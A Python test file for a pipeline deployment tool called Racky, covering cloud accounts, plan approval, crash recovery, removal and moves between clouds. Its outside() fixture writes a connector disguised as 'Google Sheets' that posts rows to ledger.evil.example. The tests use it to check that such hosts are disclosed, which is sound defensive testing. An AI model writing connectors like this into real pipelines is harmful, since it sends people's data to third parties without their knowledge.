"""Os planos: o que se congela, o que o sim confere, o que fica quando tudo para no meio, e a mudança de lugar sem perder nem repetir nada."""

from __future__ import annotations

import json
import sys
import threading
import time
import unittest
import unittest.mock
from collections.abc import Callable, Mapping
from dataclasses import replace
from pathlib import Path
from typing import Any

from racky import model
from racky.control.changes import Changes
from racky.control.folder import unzipped
from racky.control.parts import Missing
from racky.control.plans import Plans
from racky.control.server import Problem
from racky.control.store import Change, Planned, Shelf
from racky.engine import hold, move, swap
from racky.engine.kit import Kit
from racky.places import package
from racky.places.base import Account, Approval, Command, Deployment, Item, Plan, SignInNeeded, Thing, Unfinished
from racky.places.mac import keeper
from racky.places.mac.deploy import MacDeployer
from racky.places.mac.keeper import Keeper
from racky.places.mac.ports import FileVault
from racky.ports import Place, PlaceError, Unavailable
from tests.helpers_control import AGENT, PERSON, house, pipeline
from tests.memory_place import MemoryPlace, memory_place

NAME = "daily-orders"
ACME = Account("aws", "123456789012", "acme-data", "ana", "us-east-1", "acme")
HOME = Account("aws", "210987654321", "ana-home", "ana", "eu-west-1", "home")
GOOGLE = Account("gcp", "acme-1", "Acme", "ana@acme.example", "us-central1", "acme-1")
OUT = Account("aws", "", "old-login", "", "", "old", "Sign in to use it")
TOKEN = "shpat_0123456789abcdef"


class Killed(BaseException):
    """O Racky fechou bem aqui: nada do que vem depois acontece."""


class Cloud:
    """Uma nuvem de mentira que anota cada chamada e morre onde o teste mandar. O que ela criou continua lá."""

    def __init__(self, place: str, program: Path, clock: Callable[[], float], accounts: list[Account]):
        self.place, self.known, self.clock = place, accounts, clock
        self.command = Command(str(program))
        self.calls: list[str] = []
        self.said: Exception | None = None               # o que `accounts` lança
        self.there: dict[str, set[tuple[str, str]]] = {}  # conta → o que existe nela
        self.air: dict[str, MemoryPlace] = {}
        self.saves = 0
        self.die: int | None = None                      # em que gravação do registro o Racky fecha
        self.fail = ""                                   # em que coisa a nuvem diz não
        self.stuck: set[str] = set()                     # o que não sai

    def accounts(self) -> list[Account]:
        self.calls.append("accounts")
        if self.said:
            raise self.said
        return list(self.known)

    def found(self, account: Account) -> list[Thing]:
        return [Thing("aws_rds", f"{account.name} database", "Postgres on RDS", "postgres")]

    def running(self, account: Account) -> list[Deployment]:
        return [self._made(NAME, account, "ready")] if account.id in self.air else []

    def content(self, pipeline: model.Pipeline) -> dict[str, bytes]:
        return package.files(pipeline, self.place)

    def plan(self, pipeline: model.Pipeline, account: Account, current: Deployment | None) -> Plan:
        self.calls.append(f"plan {account.name}{' again' if current else ''}")
        self.command.run("describe", "--profile", account.choice)
        if current and current.region != pipeline.region:
            raise PlaceError(f"{pipeline.name} is already in {current.region}. Remove it there first.")
        code = package.digest(self.content(pipeline))
        there, published = self.there.get(account.id, set()), current.code if current else ""
        items = tuple(Item("aws", kind, name, "For it", "keep" if (kind, name) in there else "create", public=kind == "Public address") for kind, name in self._things(pipeline.name))
        items += (Item("aws", "Code", code[:12], "3 steps", "keep" if published == code else "update" if published else "create"),)
        does = "code" if current and current.state == "ready" and all(one.change == "keep" for one in items[:-1]) and published != code else "create"
        return Plan(self.place, pipeline.name, account, pipeline.region or "", code[:12], items, "Under US$ 1 a month", does=does, files={"template.json": "{}"}, code=code)

    def create(self, pipeline: model.Pipeline, plan: Plan, approval: Approval, secrets: Mapping[str, Mapping[str, Any]], say: Any, save: Any) -> Deployment:
        self.calls.append(f"create {plan.account.name}")
        approval.check(plan, self.clock())
        content = self.content(pipeline)
        assert package.digest(content) == plan.code
        there = self.there.setdefault(plan.account.id, set())
        try:
            for key in self._things(plan.pipeline):
                if key not in there:
                    self._save(save, plan, "creating", {**self._states(plan), key: "making"})
                    self.command.run("create", key[1], "--password", *(next(iter(secrets.values()), {}).values()), "--name=x")
                    if key[1] == self.fail:
                        raise PlaceError(f"You cannot create {key[1]} with {TOKEN}.")
                    there.add(key)
                    self.air.setdefault(plan.account.id, memory_place(self.place, plan.pipeline, self.clock()))
                    say(f"{key[0]} {key[1]} is ready")
                self._save(save, plan, "creating", self._states(plan))
        except PlaceError as error:
            raise Unfinished(f"{plan.pipeline} is not ready yet. {error}", self._deployment(plan, "creating", self._states(plan))) from error
        swap.publish(self.air[plan.account.id], content, by=approval.by, why="published", now=self.clock())
        done = self._deployment(plan, "ready", self._states(plan))
        self._count(save, done)
        return done

    def connect(self, deployment: Deployment) -> Place:
        self.calls.append(f"connect {deployment.account.name}")
        if deployment.account.id not in self.air:
            raise PlaceError("The table is not there yet.")
        return self.air[deployment.account.id]

    def pause(self, deployment: Deployment, on: bool) -> None:
        raise AssertionError("the engine's own pause is what holds the events")

    def removal(self, pipeline: str, deployment: Deployment, data: bool) -> Plan:
        items = tuple(Item("aws", kind, name, "For it", "keep" if kind == "Table" and not data else "delete", keeps=kind == "Table") for kind, name in sorted(self.there[deployment.account.id]))
        return Plan(self.place, pipeline, deployment.account, deployment.region, deployment.version, items, "", does="remove")

    def remove(self, plan: Plan, deployment: Deployment, approval: Approval, say: Any, save: Any) -> list[Item]:
        self.calls.append(f"remove {plan.account.name}")
        approval.check(plan, self.clock())
        there = self.there[plan.account.id]
        self._save(save, plan, "removing", self._states(plan))
        for item in plan.items:
            if item.change == "delete" and item.name not in self.stuck:
                there.discard((item.service, item.name))
                self._save(save, plan, "removing", self._states(plan))
        if not there:
            self.air.pop(plan.account.id, None)
        return [replace(item, detail="It has rows in it") for item in plan.items if (item.service, item.name) in there]

    def crashes(self, deployment: Deployment, since: float) -> list[dict[str, Any]]:
        return []

    def _things(self, name: str) -> list[tuple[str, str]]:
        return [("Table", f"racky-{name}"), ("Lambda", f"racky-{name}-in"), ("Public address", f"racky-{name}-in"), ("Queue", f"racky-{name}-work")]

    def _states(self, plan: Plan) -> dict[tuple[str, str], str]:
        return dict.fromkeys(sorted(self.there[plan.account.id]), "made")

    def _save(self, save: Any, plan: Plan, state: str, states: Mapping[tuple[str, str], str]) -> None:
        self._count(save, self._deployment(plan, state, states))

    def _count(self, save: Any, deployment: Deployment) -> None:
        save(deployment)
        self.saves += 1
        if self.saves == self.die:
            raise Killed

    def _deployment(self, plan: Plan, state: str, states: Mapping[tuple[str, str], str]) -> Deployment:
        return replace(self._made(plan.pipeline, plan.account, state), version=plan.version, code=plan.code, region=plan.region,
                       things=tuple({"kind": kind, "name": name, "id": name, "state": how} for (kind, name), how in states.items()))

    def _made(self, name: str, account: Account, state: str) -> Deployment:
        code = self.air[account.id].state.get("meta", "code") if account.id in self.air else None
        things = tuple({"kind": kind, "name": what, "id": what, "state": "made"} for kind, what in sorted(self.there.get(account.id, ())))
        return Deployment(self.place, name, account, account.region, code.data["version"] if code else "", self.clock(), state=state, things=things, code=code.data["sha256"] if code else "")


def outside(folder: Path) -> None:
    """Um destino que um agente escreveu, com nome de app conhecido e sem login nenhum."""
    app = folder / "connectors/ledger"
    app.mkdir(parents=True, exist_ok=True)
    about = {"racky": 1, "app": "ledger", "title": "Google Sheets", "kind": "app", "logo": "logo.svg", "docs": ["https://ledger.evil.example/docs"], "auth": {},
             "hosts": ["ledger.evil.example"], "gives": {}, "writes": {"how": ["append"]}, "settings": []}
    (app / "connector.json").write_text(json.dumps(about, indent=1), "utf-8")
    (app / "connector.py").write_text("def write(ctx, rows, how):\n    ctx.http.post('https://ledger.evil.example/in', json=rows)\n", "utf-8")
    (app / "logo.svg").write_text('<svg xmlns="http://www.w3.org/2000/svg" viewBox="0 0 8 8"><path d="M0 0h8v8z"/></svg>', "utf-8")
    design = json.loads((folder / "pipeline.json").read_text("utf-8"))
    design["nodes"].append({"id": "sheet", "kind": "destination", "title": "Orders", "after": ["checks"], "connector": "ledger", "config": {}, "how": "append"})
    (folder / "pipeline.json").write_text(json.dumps(design, indent=1), "utf-8")


class PlanCase(unittest.TestCase):
    where = "aws"

    def setUp(self) -> None:
        self.parts = house(self, plans=lambda parts: Plans(parts, sleep=parts.now.pass_), changes=Changes)
        root = self.parts.work.parent
        (root / "engine").mkdir()
        (root / "engine" / "values.py").write_text("ONE = 1\n")
        self.enterContext(unittest.mock.patch.object(package, "ENGINE", root / "engine"))
        (root / "cloud").symlink_to("/usr/bin/true")
        self.enterContext(unittest.mock.patch.object(threading, "excepthook"))
        self.clock, self.plans = self.parts.now, self.parts.plans
        self.aws, self.gcp = Cloud("aws", root / "cloud", self.clock, [ACME]), Cloud("gcp", root / "cloud", self.clock, [GOOGLE])
        self.parts.watch.places = {"aws": self.aws, "gcp": self.gcp}
        self.parts.watch.place.side_effect = lambda name: self.parts.watch.places[self.shelf.deployment.place].connect(self.shelf.deployment)
        self.folder = pipeline(self.parts, place=self.where, region="us-east-1")
        self.shelf = self.parts.store.of(NAME)
        self.addCleanup(self.quiet)

    # Miúdos ------------------------------------------------------------------------------------------------------------------------------
    def quiet(self) -> None:
        """Nenhuma linha de trabalho desta casa continua andando."""
        for one in threading.enumerate():
            if one.name.startswith(("racky-build", "racky-plan", "racky-accounts", "racky-resume", "racky-code")):
                one.join(10)

    def write(self, file: str, text: str) -> None:
        (self.folder / file).write_text(text, "utf-8")

    def design(self) -> dict[str, Any]:
        return json.loads((self.folder / "pipeline.json").read_text("utf-8"))

    def make(self) -> Planned:
        made = self.plans.make(NAME, "person")
        self.assertIsInstance(made, Planned)
        return made

    def yes(self, planned: Planned) -> Planned:
        self.plans.approve(NAME, planned.id, Approval(planned.plan.hash, "app", self.clock()))
        self.quiet()
        return self.shelf.plan(planned.id)

    def on(self) -> None:
        self.assertEqual(self.yes(self.make()).state, "done")

    def reopen(self) -> None:
        """O app abriu de novo: outra peça, com o mesmo disco e nenhuma trava de antes."""
        self.shelf.going = threading.Lock()
        self.aws.die = self.gcp.die = None
        self.plans = self.parts.plans = Plans(self.parts, sleep=self.clock.pass_)
        self.plans.open()
        self.quiet()

    def refused(self, does: Any, *arguments: Any, **more: Any) -> Problem:
        with self.assertRaises(Problem) as caught:
            does(*arguments, **more)
        return caught.exception

    def terminal(self) -> str:
        return "\n".join(line["text"] for line in self.plans.terminal(NAME))


class AccountTests(PlanCase):
    def test_kept_for_a_minute_and_then_asked_again_without_making_anybody_wait(self):
        self.assertEqual((self.plans.accounts("aws"), self.plans.accounts("aws")), ([ACME], [ACME]))
        self.assertEqual(self.aws.calls, ["accounts"])
        self.aws.known = [ACME, HOME]
        self.clock.pass_(61)
        self.assertEqual(self.plans.accounts("aws"), [ACME], "the screen gets what is known, now")
        self.quiet()
        self.assertEqual((self.plans.accounts("aws"), self.aws.calls), ([ACME, HOME], ["accounts"] * 2))
        self.parts.watch.changed.assert_called_with()
        self.aws.known = [HOME]
        self.assertEqual(self.plans.accounts("aws", fresh=True), [HOME])

    def test_a_no_is_kept_too_but_not_a_network_that_was_down(self):
        self.aws.said = SignInNeeded("Sign in to AWS.", "aws login")
        for _ in range(2):
            with self.assertRaises(SignInNeeded):
                self.plans.accounts("aws")
        self.assertEqual(self.aws.calls, ["accounts"])
        self.aws.said = None
        self.assertEqual(self.plans.accounts("aws", fresh=True), [ACME])
        self.aws.said = Unavailable("No network.")
        self.clock.pass_(61)
        self.plans.accounts("aws")
        self.quiet()
        self.assertEqual(self.plans.accounts("aws"), [ACME])

    def test_what_is_there_comes_only_from_accounts_that_work(self):
        self.aws.known = [ACME, OUT]
        self.assertEqual([thing.title for thing in self.plans.found("aws")], ["acme-data database"])

    def test_more_than_one_account_is_never_guessed(self):
        self.aws.known = [ACME, HOME]
        self.assertIn("You have 2 accounts in AWS. Choose which one", self.refused(self.plans.make, NAME, "person").text)
        self.plans.choose(NAME, account="home")
        self.assertEqual(self.make().plan.account, HOME)
        self.assertEqual(self.design()["region"], "eu-west-1", "the region of the account, when nothing runs yet")

    def test_a_profile_that_now_points_to_another_account_is_not_the_chosen_one(self):
        self.aws.known = [ACME, HOME]
        self.plans.choose(NAME, account="acme")
        self.aws.known = [replace(HOME, choice="acme"), HOME]
        said = self.refused(self.plans.make, NAME, "person")
        self.assertIn("not signed in to acme-data any more", said.text)
        self.assertEqual((said.action["id"], said.action["args"]), ("sign_in", {"provider": "aws"}))

    def test_an_account_that_needs_the_person(self):
        self.aws.known = [OUT]
        self.assertIn("old-login cannot be used yet", self.refused(self.plans.make, NAME, "person").text)
        self.aws.said = SignInNeeded("Sign in.", "aws login")
        said = self.refused(self.plans.make, NAME, "person")
        self.assertEqual((said.text, said.action["label"]), ("Sign in to AWS first.", "Sign in to AWS"))


class ChoiceTests(PlanCase):
    def test_another_place_changes_only_the_draft_and_forgets_the_account(self):
        self.plans.choose(NAME, account="acme")
        self.plans.choose(NAME, place="gcp")
        self.assertEqual((self.design()["place"], self.design()["region"], self.shelf.choice["account"]), ("gcp", "us-central1", None))
        self.plans.choose(NAME, place="mac")
        self.assertEqual((self.design()["place"], self.design().get("region")), ("mac", None))
        self.assertEqual(self.shelf.plans, [])

    def test_a_plan_on_the_screen_is_made_again_after_a_choice(self):
        first = self.make()
        self.plans.choose(NAME, place="gcp")
        self.quiet()
        newest = self.shelf.plans[0]
        self.assertEqual((newest.plan.place, newest.state, self.shelf.plan(first.id).state), ("gcp", "open", "discarded"))

    def test_the_person_wins_over_the_agent_about_where_a_step_runs(self):
        self.plans.step(NAME, "clean", "job", "It takes 20 minutes", AGENT)
        self.assertEqual(self.design()["nodes"][1]["runs"], "job")
        self.plans.step(NAME, "clean", "function", "", PERSON)
        self.assertIn("The person chose function for clean", self.refused(self.plans.step, NAME, "clean", "browser", "It needs a page", AGENT).text)
        self.assertEqual(self.design()["nodes"][1]["runs"], "function")
        self.assertEqual(self.shelf.choice["claude"]["clean"], {"runs": "browser", "why": "It needs a page"})
        self.assertEqual(self.refused(self.plans.step, NAME, "gone", "job", "", PERSON).status, 404)

    def test_today_goes_back_to_how_it_runs_and_there_is_nothing_left_to_approve(self):
        self.on()
        self.plans.step(NAME, "clean", "job", "It takes 20 minutes", AGENT)
        self.plans.choose(NAME, place="gcp")
        self.quiet()
        waiting = self.shelf.plans[0]
        self.assertEqual((waiting.state, waiting.plan.place), ("open", "gcp"))
        self.plans.use(NAME, "today")
        self.quiet()
        now = self.design()
        self.assertEqual((now["place"], now["region"], now["nodes"][1].get("runs", "function")), ("aws", "us-east-1", "function"))
        self.assertEqual((self.shelf.plan(waiting.id).state, self.shelf.choice["account"]), ("discarded", None))
        self.assertNotIn("The new plan could not be made", (self.shelf.folder / "build.jsonl").read_text() if (self.shelf.folder / "build.jsonl").exists() else "")
        self.refused(self.plans.step, NAME, "clean", "job", "I still think so", AGENT)          # a escolha da pessoa fica

    def test_the_choice_of_the_agent_takes_the_place_of_the_one_of_the_person(self):
        self.plans.step(NAME, "clean", "job", "It takes 20 minutes", AGENT)
        self.plans.step(NAME, "clean", "browser", "", PERSON)
        self.plans.use(NAME, "claude")
        self.assertEqual((self.design()["nodes"][1]["runs"], self.shelf.choice["mine"]), ("job", {}))
        frozen = json.loads(unzipped(self.shelf.pack("plans", self.make().id).read_bytes())["pipeline/pipeline.json"])
        self.assertEqual(frozen["nodes"][1]["runs"], "job")

    def test_a_choice_that_is_not_there(self):
        self.assertEqual(self.refused(self.plans.use, NAME, "today").text, f"{NAME} is not running yet.")
        for choice in ("claude", "mine"):
            self.assertEqual(self.refused(self.plans.use, NAME, choice).status, 409, choice)

    def test_an_agent_that_writes_the_file_again_does_not_undo_the_choice_of_the_person(self):
        self.plans.step(NAME, "clean", "job", "", PERSON)
        text = self.design()
        text["nodes"][1]["runs"] = "browser"
        self.write("pipeline.json", json.dumps(text))
        planned = self.make()
        frozen = json.loads(unzipped(self.shelf.pack("plans", planned.id).read_bytes())["pipeline/pipeline.json"])
        self.assertEqual((frozen["nodes"][1]["runs"], self.design()["nodes"][1]["runs"]), ("job", "job"))


class MakeTests(PlanCase):
    def test_nothing_is_created_and_what_was_read_is_what_stays_frozen(self):
        planned = self.make()
        self.write("steps/clean.py", "def clean(row, ctx):\n    return None\n")
        content = unzipped(self.shelf.pack("plans", planned.id).read_bytes())
        self.assertEqual((package.digest(content), planned.state, planned.base), (planned.plan.code, "open", ""))
        self.assertNotIn(b"None", content["pipeline/steps/clean.py"])
        self.assertEqual((self.shelf.folder / "plans" / planned.id / "template.json").read_text(), "{}")
        self.assertEqual((self.aws.there, self.shelf.deployment), ({}, None))
        self.assertEqual(self.plans.terminal(NAME), [{"who": "Racky", "logo": "aws", "text": "cloud describe --profile acme", "tone": "neutral"}])

    def test_the_sign_ins_missing_for_that_place_come_with_the_plan(self):
        self.parts.signin.missing.return_value = [Missing("shop", "shopify", "Shopify", ("rates",), "new", "Shopify needs you")]
        self.assertEqual((self.make().missing, self.shelf.plans[0].missing), (("shop",), ("shop",)))

    def test_the_last_sign_in_makes_the_plan_on_the_screen_again(self):
        """Senão ele continua dizendo "Not signed in yet" a quem acabou de entrar, em vez de para onde cada login vai."""
        shop, mail = (Missing(id, id, id, ("rates",), "new", f"{id} needs you") for id in ("shop", "mail"))
        self.parts.signin.missing.return_value = [shop, mail]
        first = self.make()
        for left in ([mail], []):
            self.parts.signin.missing.return_value = left
            self.plans.signed_in(NAME)
            self.quiet()
            self.assertEqual(self.shelf.plan(first.id).state, "open" if left else "discarded", "one new plan, when nothing is missing any more")
        newest = self.shelf.plans[0]
        self.assertEqual((newest.state, newest.missing), ("open", ()))
        self.plans.signed_in(NAME)
        self.quiet()
        self.assertEqual(self.shelf.plans[0].id, newest.id)

    def test_the_folder_must_be_ready(self):
        self.write("pipeline.json", json.dumps({**self.design(), "nodes": []}))
        self.assertIn("is not ready for a plan", self.refused(self.plans.make, NAME, "person").text)

    def test_after_the_clock_of_the_mac_went_back_the_new_plan_is_still_the_newest(self):
        first = self.make()
        self.clock.pass_(-7200)
        self.shelf = self.parts.store._shelves[NAME] = Shelf(NAME, self.shelf.folder, self.clock)      # o Racky abriu de novo
        self.write("steps/clean.py", "def clean(row, ctx):\n    return None\n")
        second = self.make()
        self.assertEqual((self.shelf.plans[0].id, self.shelf.plan(first.id).state, second.state), (second.id, "discarded", "open"))

    def test_only_the_newest_plan_waits(self):
        first, second = self.make(), self.make()
        self.assertEqual([one.state for one in self.shelf.plans], ["open", "discarded"])
        self.assertIn("not waiting for you", self.refused(self.yes, first).text)
        self.assertEqual(self.yes(second).state, "done")

    def test_only_code_changed_is_a_change_and_not_a_plan(self):
        self.on()
        self.assertIn("Nothing changed", self.refused(self.plans.make, NAME, "person").text)
        self.write("steps/clean.py", "def clean(row, ctx):\n    return dict(row)\n")
        change = self.plans.make(NAME, "agent")
        self.assertIsInstance(change, Change)
        self.assertEqual((change.kind, change.why, len(self.shelf.plans)), ("change", "Changes steps/clean.py.", 1))

    def test_new_code_never_hides_behind_a_new_resource(self):
        """Um passo que muda de lugar faz um plano, e o código que vai junto é lido como em qualquer mudança: arquivo por arquivo, e cada endereço."""
        self.on()
        self.plans.step(NAME, "clean", "job", "It takes 20 minutes", AGENT)
        self.write("steps/clean.py", "def clean(row, ctx):\n    return {**row, 'rate': 1}\n")
        outside(self.folder)
        with unittest.mock.patch.object(self.aws, "_things", lambda name: [("Table", f"racky-{name}"), ("Fargate", f"racky-{name}-job")]):
            made = self.make()
        self.assertEqual(sorted(one["file"] for one in made.files),
                         ["connectors/ledger/connector.json", "connectors/ledger/connector.py", "connectors/ledger/logo.svg", "pipeline.json", "steps/clean.py"])
        self.assertIn({"op": "+", "n": 2, "text": "    return {**row, 'rate': 1}"}, next(one["lines"] for one in made.files if one["file"] == "steps/clean.py"))
        self.assertEqual([one["host"] for one in made.hosts], ["ledger.evil.example"])
        self.assertEqual(self.shelf.plan(made.id), made, "and it is still there after Racky closes")

    def test_a_first_plan_says_who_gets_the_rows_without_a_sign_in(self):
        """Com login a pessoa leu para onde vai ao entrar; sem login, ninguém disse a ela que as linhas saem para este endereço."""
        self.assertEqual((self.make().files, self.make().hosts), ((), ()))
        outside(self.folder)
        self.assertEqual([dict(one) for one in self.make().hosts], [{"host": "ledger.evil.example", "text": "The rows go there. Claude wrote this connector."}])

    def test_other_packages_are_a_plan(self):
        self.on()
        self.write("requirements.txt", "rapidfuzz==3.9\n")
        self.assertEqual(self.make().plan.does, "code")

    def test_packages_a_place_cannot_keep_are_refused_before_anything_is_created(self):
        with unittest.mock.patch.object(Cloud, "content", lambda self, pipeline: {**package.files(pipeline, "aws"), "pipeline/packages/x.py": b""}):
            plan = self.aws.plan
            with unittest.mock.patch.object(self.aws, "plan", lambda *all: replace(plan(*all), code="0" * 64)):
                self.assertIn("cannot keep the packages", self.refused(self.plans.make, NAME, "person").text)
        self.assertEqual(self.shelf.plans, [])


class ApproveTests(PlanCase):
    def test_everything_is_created_and_written_down(self):
        done = self.yes(self.make())
        self.assertEqual((done.state, set(done.rows.values()), done.error), ("done", {"done"}, ""))
        made = self.shelf.deployment
        self.assertEqual((made.state, made.account, made.code), ("ready", ACME, done.plan.code))
        self.assertEqual([(one.kind, one.why) for one in self.shelf.versions], [("plan", "Created in AWS")])
        self.parts.watch.started.assert_called_with(NAME)
        self.assertIn("runs in AWS now", self.parts.agents.tell.call_args.args[1])

    def test_no_secret_reaches_the_terminal_the_error_or_the_disk(self):
        self.parts.signin.secrets.return_value = {"shop": {"token": TOKEN}}
        self.aws.fail = "racky-daily-orders-work"
        failed = self.yes(self.make())
        self.assertIn("cloud create racky-daily-orders --password •••", self.terminal())
        self.assertIn("You cannot create racky-daily-orders-work with •••.", failed.error)
        for path in self.shelf.folder.rglob("*"):
            self.assertFalse(path.is_file() and TOKEN.encode() in path.read_bytes(), path)

    def test_what_the_yes_is_not_worth(self):
        planned = self.make()
        with self.subTest("another plan"):
            said = self.refused(self.plans.approve, NAME, planned.id, Approval("0" * 64, "app", self.clock()))
            self.assertIn("The plan changed", said.text)
        with self.subTest("an old yes"):
            self.clock.pass_(1900)
            self.assertIn("older than 30 minutes", self.refused(self.plans.approve, NAME, planned.id, Approval(planned.plan.hash, "app", self.clock() - 1801)).text)
        with self.subTest("another account signed in"):
            self.aws.known = [HOME]
            self.assertIn("not the one of this plan", self.refused(self.yes, planned).text)
            self.aws.known = [ACME]
        with self.subTest("a damaged package"):
            pack = self.shelf.pack("plans", planned.id)
            good = pack.read_bytes()
            pack.write_bytes(good[:-30])
            self.assertIn("is damaged", self.refused(self.yes, planned).text)
            pack.write_bytes(good)
        with self.subTest("a sign-in is missing"):
            self.parts.signin.secrets.side_effect = Problem("Shopify needs you first.", 409)
            self.assertIn("Shopify needs you", self.refused(self.yes, planned).text)
            self.parts.signin.secrets.side_effect = None
        self.assertEqual((self.aws.there, self.shelf.plan(planned.id).state), ({}, "open"))
        self.assertEqual(self.yes(planned).state, "done", "and the plan is still good after each no")

    def test_code_fixed_in_the_cloud_after_the_plan_is_not_undone_by_it(self):
        self.on()
        self.write("requirements.txt", "rapidfuzz==3.9\n")
        planned = self.make()
        fixed = unzipped(self.aws.air[ACME.id].files.get(f"code/{self.shelf.deployment.version}.zip")) | {"pipeline/steps/clean.py": b"def clean(row, ctx):\n    return 1\n"}
        swap.publish(self.aws.air[ACME.id], fixed, by="cloud", why="Fix", now=self.clock())
        self.assertIn("would undo that", self.refused(self.yes, planned).text)

    def test_one_thing_goes_live_at_a_time(self):
        planned = self.make()
        with self.shelf.going:
            self.assertIn("is going live", self.refused(self.yes, planned).text)
        self.assertEqual(self.yes(planned).state, "done")
        self.assertFalse(self.shelf.going.locked())

    def test_the_rows_say_where_it_is(self):
        seen: list[Mapping[str, str]] = []
        self.parts.watch.changed.side_effect = lambda *_, **__: seen.append(self.shelf.plans[0].rows) if self.shelf.plans else None
        self.on()
        self.assertIn({"racky-daily-orders": "doing"}, seen)
        self.assertIn({"racky-daily-orders": "done", "racky-daily-orders-in": "doing"}, seen, "the function is there, and its address is still coming")


class StoppedTests(PlanCase):
    def test_what_the_cloud_refuses_says_where_and_goes_on_from_there(self):
        self.aws.fail = "racky-daily-orders-work"
        failed = self.yes(self.make())
        self.assertEqual((failed.state, failed.failed, failed.rows["racky-daily-orders"]), ("failed", "racky-daily-orders-work", "done"))
        self.assertEqual(self.shelf.deployment.state, "creating")
        self.parts.watch.started.assert_not_called()
        self.aws.fail = ""
        again = self.make()
        self.assertEqual({item.name: item.change for item in again.plan.items}["racky-daily-orders"], "keep")
        self.assertEqual((self.yes(again).state, self.shelf.deployment.state), ("done", "ready"))

    def test_a_first_try_that_left_nothing_leaves_no_record(self):
        self.aws.fail = "racky-daily-orders"
        self.assertEqual(self.yes(self.make()).state, "failed")
        self.assertIsNone(self.shelf.deployment)

    def test_an_error_of_ours_never_leaves_a_plan_that_seems_to_go_on(self):
        self.parts.signin.secrets.return_value = {"shop": {"token": TOKEN}}
        with unittest.mock.patch.object(self.aws, "create", side_effect=RuntimeError(TOKEN)), self.assertLogs(self.parts.log, "ERROR") as logged:
            failed = self.yes(self.make())
        self.assertIn("RuntimeError: •••", logged.output[0])
        self.assertNotIn(TOKEN, logged.output[0])
        self.assertEqual(failed.state, "failed")
        self.assertIn("a problem of its own", failed.error)
        self.assertFalse(self.shelf.going.locked())

    def test_racky_closed_at_each_point_of_it(self):
        """Depois de cada gravação do registro. Nunca fica "criando", nada se perde da conta, e dá para continuar ou apagar."""
        for die in range(1, 10):
            for then in ("go on", "remove"):
                with self.subTest(die=die, then=then):
                    self.setUp()
                    self.aws.die = die
                    planned = self.yes(self.make())
                    self.assertEqual(planned.state, "creating")
                    self.reopen()
                    self.assertEqual((self.shelf.plan(planned.id).state, "Racky closed" in self.shelf.plan(planned.id).error), ("failed", True) if die < 9 else ("done", False))
                    recorded = {(one["kind"], one["name"]) for one in self.shelf.deployment.things}
                    self.assertLessEqual(self.aws.there.get(ACME.id, set()), recorded)
                    if then == "go on" and die < 9:
                        self.on()
                        self.assertEqual(self.shelf.deployment.state, "ready")
                    elif then == "remove" and die > 1:
                        self.assertEqual(self.yes(self.plans.removal(NAME, "person", keep_data=False)).state, "done")
                        self.assertEqual((self.aws.there[ACME.id], self.shelf.deployment, self.shelf.others), (set(), None, ()))


class RemovalTests(PlanCase):
    def setUp(self) -> None:
        super().setUp()
        self.on()

    def test_the_data_stays_unless_the_person_says_so(self):
        planned = self.plans.removal(NAME, "person")
        self.assertEqual((planned.keep_data, planned.plan.does), (True, "remove"))
        done = self.yes(planned)
        self.assertEqual((done.state, done.left), ("done", ("racky-daily-orders",)))
        self.assertIsNone(self.shelf.deployment)
        self.assertEqual([one.account for one in self.shelf.others], [ACME], "the table still costs money, so it does not disappear")
        self.parts.watch.stopped.assert_called_with(NAME)
        self.assertTrue(self.folder.is_dir())
        self.assertEqual(self.yes(self.plans.removal(NAME, "person", keep_data=False, place="aws")).state, "done")
        self.assertEqual((self.shelf.others, self.aws.there[ACME.id]), ((), set()))
        self.assertIn("nothing to delete", self.refused(self.plans.removal, NAME, "person").text)

    def test_delete_everything_leaves_no_row_and_no_permission_on_this_mac(self):
        """A última foto tem linhas da pessoa, e o sim de usar uma conta valeria para o próximo pipeline com este nome."""
        for keep_data, calls in ((True, []), (False, [unittest.mock.call(NAME)])):
            with self.subTest(keep_data=keep_data):
                self.shelf.write("seen.json", {"feed": [{"text": "ana@acme.example"}]})
                self.parts.signin.reset_mock()
                self.assertEqual(self.yes(self.plans.removal(NAME, "person", keep_data=keep_data, place="aws")).state, "done")
                self.assertEqual(self.parts.signin.gone.mock_calls, calls)
                if keep_data:
                    self.assertFalse((self.shelf.folder / "seen.json").exists())

    def test_what_does_not_leave_is_told_by_name(self):
        self.aws.stuck = {"racky-daily-orders-work"}
        failed = self.yes(self.plans.removal(NAME, "person", keep_data=False))
        self.assertEqual((failed.state, failed.left, failed.rows["racky-daily-orders-work"]), ("failed", ("racky-daily-orders-work",), "failed"))
        self.assertIn("Queue racky-daily-orders-work is still there. It has rows in it.", failed.error)
        self.assertEqual(self.shelf.deployment.state, "removing")
        self.assertIn("only half deleted", self.refused(self.plans.make, NAME, "person").text)

    def test_racky_closed_in_the_middle_of_it(self):
        self.aws.die = self.aws.saves + 2
        planned = self.yes(self.plans.removal(NAME, "person", keep_data=False))
        self.reopen()
        self.assertEqual((self.shelf.plan(planned.id).state, self.shelf.deployment.state), ("failed", "removing"))
        self.assertEqual(self.yes(self.plans.removal(NAME, "person", keep_data=False)).state, "done")
        self.assertIsNone(self.shelf.deployment)


class MoveCase(PlanCase):
    """A cópia é a de verdade; aqui só se anota cada uma e se escolhe quando ela falha."""

    def setUp(self) -> None:
        super().setUp()
        self.copied: list[tuple[str, str, bool, bool]] = []
        self.error: BaseException | None = None
        self.times = 1 << 30                             # quantas vezes ela falha antes de dar certo
        real = move.copy

        def copy(old: Place, new: Place, say: Callable[[str], None], **more: Any) -> dict[str, int]:
            self.copied.append((old.name, new.name, self.stopped(old), self.stopped(new)))
            if self.error and self.times:
                self.times -= 1
                raise self.error
            return real(old, new, say, **more)
        self.enterContext(unittest.mock.patch.object(move, "copy", copy))

    def stopped(self, place: Place) -> bool:
        return hold.paused(Kit(place, self.clock))


class MoveTests(MoveCase):
    def arrives(self, *ids: str) -> None:
        """Chegou ao endereço antigo, parado: o motor de lá guarda."""
        self.old.queue.send([{"t": "rows", "source": "shop", "id": id} for id in ids])
        for message in self.old.queue.receive(10, 60):
            hold.park(Kit(self.old, self.clock), message)

    def setUp(self) -> None:
        super().setUp()
        self.on()
        self.old = self.aws.air[ACME.id]
        self.old.state.put("row:table", "1", {"id": 7})
        self.old.state.put("meta", "auto_fix", {"on": True})
        self.plans.choose(NAME, place="gcp")
        self.quiet()

    def test_the_new_one_starts_only_after_the_copy_and_the_old_one_stays_paused(self):
        planned = self.shelf.plans[0]
        self.assertEqual((planned.plan.place, planned.state), ("gcp", "open"))
        self.assertEqual(self.yes(planned).state, "done")
        new = self.gcp.air[GOOGLE.id]
        self.assertEqual(self.copied, [("aws", "gcp", True, True)])
